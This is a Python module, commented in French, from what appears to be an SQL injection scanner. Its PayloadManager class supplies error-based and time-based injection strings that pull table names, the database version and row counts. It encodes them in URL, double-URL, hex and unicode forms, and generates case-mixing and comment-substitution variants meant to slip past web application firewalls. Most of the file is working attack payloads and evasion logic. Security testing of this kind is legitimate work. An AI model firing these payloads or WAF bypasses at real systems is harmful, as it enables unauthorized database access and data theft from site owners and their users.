#!/usr/bin/env python3
"""
📦 sqli_payloads.py - Gestion des payloads, catégories, encodage
"""
from urllib.parse import quote
from config import PAYLOADS, ScannerConfig
from typing import List, Dict, Generator


class PayloadManager:
    """Gère la génération, l'encodage et la catégorisation des payloads SQLi."""

    def __init__(self, aggressive: bool = False):
        self.aggressive = aggressive
        self._payload_cache = {}

    def get_payloads(self, category: str) -> List[str]:
        """Récupère les payloads par catégorie."""
        if category not in PAYLOADS:
            return []

        payloads = list(PAYLOADS[category])

        if self.aggressive and category in ['error_based', 'time_based']:
            payloads = self._add_aggressive_payloads(payloads, category)

        return payloads

    def _add_aggressive_payloads(self, payloads: List[str], category: str) -> List[str]:
        """Ajoute des payloads agressifs pour mode avancé."""
        aggressive_additions = {
            'error_based': [
                "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
                "' AND 1=CONVERT(int,(SELECT @@version))--",
                "1' AND (SELECT COUNT(*) FROM users) > 0--",
            ],
            'time_based': [
                "' AND (SELECT CASE WHEN (1=1) THEN SLEEP(3) ELSE 0 END)--",
                "' OR (SELECT * FROM (SELECT(SLEEP(3)))a)--",
            ],
        }
        return payloads + aggressive_additions.get(category, [])

    def get_exploitation_payloads(self, backend: str) -> List[str]:
        """Récupère les payloads d'exploitation selon le backend."""
        exploitation = PAYLOADS.get('exploitation', {})
        return exploitation.get(backend.lower(), exploitation.get('mysql', []))

    def encode_payload(self, payload: str, encoding: str = 'url') -> str:
        """Encode le payload selon la méthode spécifiée."""
        if encoding == 'url':
            return quote(payload, safe='')
        elif encoding == 'double_url':
            return quote(quote(payload, safe=''), safe='')
        elif encoding == 'hex':
            return '0x' + payload.encode().hex()
        elif encoding == 'unicode':
            return ''.join(f'\\u{ord(c):04x}' for c in payload)
        return payload

    def generate_variants(self, base_payload: str) -> Generator[str, None, None]:
        """Génère des variantes d'un payload (contournement WAF basique)."""
        variants = [
            base_payload,
            base_payload.replace(' ', '/**/'),
            base_payload.replace(' ', '%20'),
            base_payload.replace('AND', 'AnD'),
            base_payload.replace('OR', 'Or'),
            base_payload.replace('SELECT', 'SeLeCt'),
            base_payload.replace('UNION', 'UnIoN'),
            base_payload.replace('SLEEP', 'SlEeP'),
            base_payload.replace("'", "%27"),
            base_payload.replace('"', '%22'),
        ]
        for v in variants:
            yield v

    def get_all_payloads_ordered(self) -> Dict[str, List[str]]:
        """
        Retourne tous les payloads dans l'ordre de détection optimal.
        Ordre: quick → error_based → union_based → boolean_based → time_based
        """
        return {
            'quick': self.get_payloads('quick'),
            'error_based': self.get_payloads('error_based'),
            'union_based': self.get_payloads('union_based'),
            'boolean_based': self.get_payloads('boolean_based'),
            'time_based': self.get_payloads('time_based'),
        }

    def count_payloads(self) -> Dict[str, int]:
        """Compte le nombre de payloads par catégorie."""
        ordered = self.get_all_payloads_ordered()
        return {cat: len(payloads) for cat, payloads in ordered.items()}

    def get_payload_info(self, payload: str) -> Dict:
        """Retourne des informations sur un payload."""
        info = {
            'payload': payload,
            'length': len(payload),
            'has_sleep': 'SLEEP' in payload.upper() or 'WAITFOR' in payload.upper(),
            'has_union': 'UNION' in payload.upper(),
            'has_comment': '--' in payload or '#' in payload,
            'quote_type': 'single' if "'" in payload else ('double' if '"' in payload else 'none'),
        }
        return info